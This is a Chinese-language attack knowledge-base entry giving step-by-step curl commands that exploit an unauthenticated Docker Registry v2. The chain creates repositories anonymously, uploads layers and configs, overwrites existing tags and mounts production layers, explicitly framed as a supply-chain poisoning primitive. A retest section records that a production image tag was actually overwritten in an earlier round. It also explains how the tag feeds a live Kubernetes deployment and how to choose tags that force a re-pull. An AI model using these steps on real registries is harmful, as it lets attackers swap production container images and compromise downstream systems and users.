# Docker Registry v2 匿名写全链：blob → manifest → 同 tag 覆写（供应链投毒原语）

## 一句话结论

`GET /v2/` 返回 `200 + {} + docker-distribution-api-version: registry/2.0` 只说明读面未鉴权；本条补齐**写面**的完整闭环：

1. `POST /v2/<new-repo>/blobs/uploads/` → `202`（复测轮为 `201`，两者都代表会话已建）+ `location(_state)` + `docker-upload-uuid`
2. `PUT <location>?digest=sha256:<...>`（`application/octet-stream`）→ `201`
3. `PUT /v2/<new-repo>/manifests/<tag>`（OCI/Docker manifest）→ `201` + digest
4. **同一 tag 第二次 PUT**（仅换 config）→ 仍 `201`，`docker-content-digest` 改变（实测 `sha256:a8688a40…` → `sha256:9df53b51…`），未被 401/409 拦截
5. `GET /v2/<new-repo>/tags/list` → `200`，tag 仍在且已指向新 digest
6. `POST /v2/<new-repo>/blobs/uploads/?mount=sha256:<layer>&from=<prod-repo>` → `201`（非 202）⇒ **零下载成本**把生产仓库真实 layer 挂进自有仓库

⇒ 任意互联网主机无需任何凭据即可创建仓库命名空间、上传任意 layer/config、创建 tag 并覆写既有 tag 指向 → 可复现的供应链投毒原语。

## 前置条件

- 零凭据：无需 Authorization / Cookie / token。
- **必须直连源站**：`unset https_proxy HTTPS_PROXY http_proxy HTTP_PROXY all_proxy ALL_PROXY NODE_USE_ENV_PROXY`，`curl --noproxy '*'`，并用 `--resolve <reg-host>:443:<origin-ip>` 钉死 SNI/Host（走平台代理会得 502 / TLS EOF）。
- 写动作只允许落 `_catalog` 中**不存在**的一次性仓库名（脚本内置 `guard_write` 白名单，对既有生产仓库的写请求直接退出）；既有仓库/tag 只做 GET/HEAD。
- 请求串行 ≥1.5s。
- 自备最小 `layer.tar.gz`（任意内容）与 config JSON（可自定义 `Entrypoint/Env`）。

## 复现步骤

### S1 定性：读面未鉴权 + 确为 distribution v2

```bash
REG='https://registry.<domain>'; IP='<origin-ip>'
C=(--noproxy '*' -sk --resolve registry.<domain>:443:$IP)
curl "${C[@]}" -D - "$REG/v2/"
# 命中：HTTP/2 200，body 逐字 {}，docker-distribution-api-version: registry/2.0
curl "${C[@]}" "$REG/v2/_catalog?n=500"
# 命中：200 {"repositories":[...]}；记下完整仓库名集合，用于挑选"不存在"的探针仓库名
```

阴性对照：对不存在的仓库打 `/v2/<nonexistent>/tags/list` 应 404，排除"全路径 200 兜底"。

### S2 匿名上传 layer blob

```bash
NEW=pwn<rand>   # 必须在 _catalog 中不存在
LOC=$(curl "${C[@]}" -D - -o /dev/null -X POST "$REG/v2/$NEW/blobs/uploads/" \
      | awk 'tolower($1)=="location:"{print $2}' | tr -d '\r')
# 期望：202（或 201）+ content-length: 0 + docker-upload-uuid
curl "${C[@]}" -X PUT "$LOC?digest=sha256:<layer_digest>" \
  -H 'Content-Type: application/octet-stream' --data-binary @layer.tar.gz -D -
# 期望：201 + docker-content-digest: sha256:<layer_digest>
```

### S3 匿名上传 config blob

```bash
LOC=$(curl "${C[@]}" -D - -o /dev/null -X POST "$REG/v2/$NEW/blobs/uploads/" \
      | awk 'tolower($1)=="location:"{print $2}' | tr -d '\r')
curl "${C[@]}" -X PUT "$LOC?digest=sha256:<config1_digest>" \
  -H 'Content-Type: application/octet-stream' --data-binary @config1.json -D -
# 期望：201
```

### S4 创建 tag（首次 manifest PUT）

```bash
curl "${C[@]}" -X PUT "$REG/v2/$NEW/manifests/<tag>" \
  -H 'Content-Type: application/vnd.oci.image.manifest.v1+json' \
  --data-binary @manifest_v1.json -D -
# 期望：201 + docker-content-digest: sha256:<digest-A>
```

manifest 最小结构：

```json
{"schemaVersion":2,"mediaType":"application/vnd.oci.image.manifest.v1+json",
 "config":{"mediaType":"application/vnd.oci.image.config.v1+json","digest":"sha256:<config>","size":302},
 "layers":[{"mediaType":"application/vnd.oci.image.layer.v1.tar+gzip","digest":"sha256:<layer>","size":127}]}
```

### S5 同 tag 覆写（决定性判据）

准备第二份 config（仅 `Cmd`/`Labels` 不同，digest 不同），上传后对**同一 tag** 再次 PUT 同一结构的 manifest：

```bash
curl "${C[@]}" -X PUT "$REG/v2/$NEW/manifests/<tag>" \
  -H 'Content-Type: application/vnd.oci.image.manifest.v1+json' \
  --data-binary @manifest_v2.json -D -
# 期望：201 + docker-content-digest: sha256:<digest-B>，且 digest-B != digest-A
curl "${C[@]}" "$REG/v2/$NEW/manifests/<tag>" -H 'Accept: application/vnd.oci.image.manifest.v1+json' -D -
# 复核：返回 digest-B
curl "${C[@]}" "$REG/v2/$NEW/tags/list"
# 期望：200 {"name":"<newrepo>","tags":["<tag>"]}
```

两次 manifest 的 `layers` 指纹完全一致、仅 `config.digest/size` 不同 → 排除"整层替换"副作用，digest 变化直接来自 tag 指向被改写。

### S6 内容寻址确定性（反证非随机化）

把 manifest 内容改回 config1 再 PUT → `201`，digest **精确回到** `sha256:<digest-A>`（与第一次逐字节相同）。说明该 registry 无随机化/时间戳注入，同 manifest 字节必得同 digest。

### S7 跨仓库 blob mount（零下载复用生产 layer）

```bash
# 先只读确认生产仓库某 tag 的 layer digest
curl "${C[@]}" "$REG/v2/<prod-repo>/manifests/<sha-tag>" \
  -H 'Accept: application/vnd.docker.distribution.manifest.v2+json'
curl "${C[@]}" -X POST "$REG/v2/$NEW/blobs/uploads/?mount=sha256:<layer_digest>&from=<prod-repo>" -D -
# 期望：201（挂载成功；202 表示未命中、需真实上传）
```

⇒ 匿名人可在**不下载**数十 MB layer 的前提下，把它直接挂进自有仓库；"复用现有 layer + 只换 config"的投毒镜像在带宽与时间上完全可行，且 from 侧零改动。

## 复测轮（finding 2909，2026-11-12T11:00–11:10Z，同目标）

目的：确认写面是否仍开放，以及「匿名覆写同名 tag」与生产镜像的等价性能否从 GitOps 侧佐证。**本轮未 PUT 任何生产 manifest、未触发 /deploy，零副作用。**

1. 写会话仍开放：`POST /v2/<probe-repo>/blobs/uploads/`（无 Authorization/Cookie）→ **HTTP 201** + `location`（含 `_state`）+ `docker-upload-uuid`。
2. 匿名真实写入：`PUT <location>?digest=sha256:<d>`，body 为 63B 无害探针 → **201**。
3. **写入生效复核（关键）**：`HEAD /v2/<probe-repo>/blobs/sha256:<d>` → **200 + content-length: 63**，与上传字节数一致。
4. 生产 tag 可匿名读且已回到干净基线：`GET /v2/<prod-repo>/manifests/<sha-tag>`（`Accept: application/vnd.docker.distribution.manifest.v2+json`）→ 200，`docker-content-digest: sha256:dc0290b5…`、`config.digest: sha256:4bca2ae1…`；此前轮投毒后 digest 为 `sha256:5d8cd662…`，两者不同 ⇒ **覆写确实曾生效，且已被还原**。
5. GitOps 侧等价性佐证（新增判据）：私有仓 `tenants/<tenant>/kustomization.yaml` 的 `images[0].newTag` = `sha-84d4e8df…`，与 registry 中可匿名覆写的 ref **逐字相同**；同目录 `20-deployment.yaml` 的三个容器（web / worker / init migrate）全部 `imagePullPolicy: IfNotPresent`。
   ⇒ 证明「匿名覆写同名 tag」不是理论风险，而是**直接等价于修改生产镜像内容**；`IfNotPresent` 同时给出选择目标的判据——只有节点尚未缓存的 sha-tag（每次 commit 产生新 tag）才会被必然重拉。
6. 控制面仍零鉴权（仅读，未利用）：`GET /api/projects/<id>` → 200 回吐 `currentSha` / `currentImage`。

复测轮踩到的三个判读坑：
- `POST blobs/uploads/` 返回 **202 或 201 都算成功**，判据是 `location` 带 `_state` + `docker-upload-uuid`，不要按单一状态码判死。
- 只看到 `PUT` 201 不足以定论，**必须 HEAD 复核 content-length**（防"接受写入但未落盘"）。
- 生产 sha-tag 可能**不出现在 `tags/list`** 里，但 `GET manifests/<ref>` 仍 200 —— 判 tag 是否存在要看 manifest GET。
- digest 比对必须固定 `Accept` 头：同一 tag 用 OCI 与 docker-v2 取到的 digest 可能不同。

## 判据速查

| 观察 | 结论 |
|---|---|
| `GET /v2/` → 200 + `{}` + `docker-distribution-api-version` | 读鉴权未启用 |
| `POST .../blobs/uploads/` → 202/201 + `location`/`docker-upload-uuid` | 写会话可建 |
| `PUT <location>?digest=` → 201 | 匿名真实写入 blob |
| `PUT manifests/<tag>` → 201 + digest | 匿名创建 tag |
| 同 tag 二次 PUT → 201 且 digest 变化 | **匿名覆写成立** |
| `?mount=&from=` → 201 | 跨仓库复用 layer |
| 生产 sha-tag 的 digest 与自己写入值一致 / 与他人记录值不同 | 线上 tag 内容已被替换 / 已回滚 |

## 内容协商矩阵（决定投毒形态，必须实测）

同一既有 tag：

- `Accept: application/vnd.oci.image.manifest.v1+json` / schema1 / 缺省 → 可能返回 schema1 prettyjws digest；
- `Accept: application/vnd.docker.distribution.manifest.v2+json` / 多类型列表 → schema2 digest。

**关键坑**：推上去的**纯 OCI** manifest，用 `Accept: oci-v1` 取 200，但用 `Accept: docker-v2` 或缺省 → **404**。若覆写既有 sha-tag 后希望兼容 docker-v2 客户端，必须同时提供 schema2 形态，否则部分客户端直接拉不到。

## 落地条件与影响边界

- 生产 Deployment 常见 `imagePullPolicy: IfNotPresent`：覆写**既有** sha-tag 只在节点尚无该 tag 缓存时生效；推**全新** sha-tag 才会必然触发拉取。
- 完整投毒链还需要"把 image 重指到新 tag"（部署控制面零鉴权写面，见 kb#28028）或目标节点无缓存；本条按**独立原语**定性，不宣称单点直达。落地打法与回滚见 kb#28329。
- 写动作必须限制在一次性探针仓库，绝不碰生产仓库/tag。

## 失败时的常见原因

1. **401 + `WWW-Authenticate: Bearer`** → 写鉴权已开启，本条不成立（读面可能仍匿名）。
2. **`POST .../blobs/uploads/` 405 / 403 DENIED** → `storage.readonly` 或维护模式，写面关闭。
3. **`PUT manifests` 404 / 400** → `Content-Type` 与 manifest 的 `mediaType` 不一致，或 tag 名写错（`sha-` 前缀需原样传）。
4. **走代理得 502 / 000 / TLS EOF** → 未 `--noproxy '*'` 或未 `--resolve` 钉源站。
5. **mount 返回 202** → 未命中，registry 要求真实上传；检查 `from` 仓库名与 digest 是否存在。
6. **同 tag 二次 PUT 返回 409** → 该 registry 开了 immutable tag 策略，覆写不成立（读面结论不受影响）。

## 与既有条目的关系

- kb#28028 已覆盖同源 registry 的匿名**读面**（`_catalog`/tags/manifest/blob）与零鉴权 Deploy System 控制面，并明确记录"写面仅到 `POST blobs/uploads` 202，未 PUT blob/manifest、未建/覆盖 tag"。
- 本条补齐该断点：blob PUT 201、manifest PUT 201、**同 tag 二次 PUT 覆写 digest**、跨仓库 mount 201，全部实测成立。
- kb#28329 是"把写原语打到真实生产 sha-tag + 零鉴权 /deploy"的落地链，本条只提供原语与生效判据。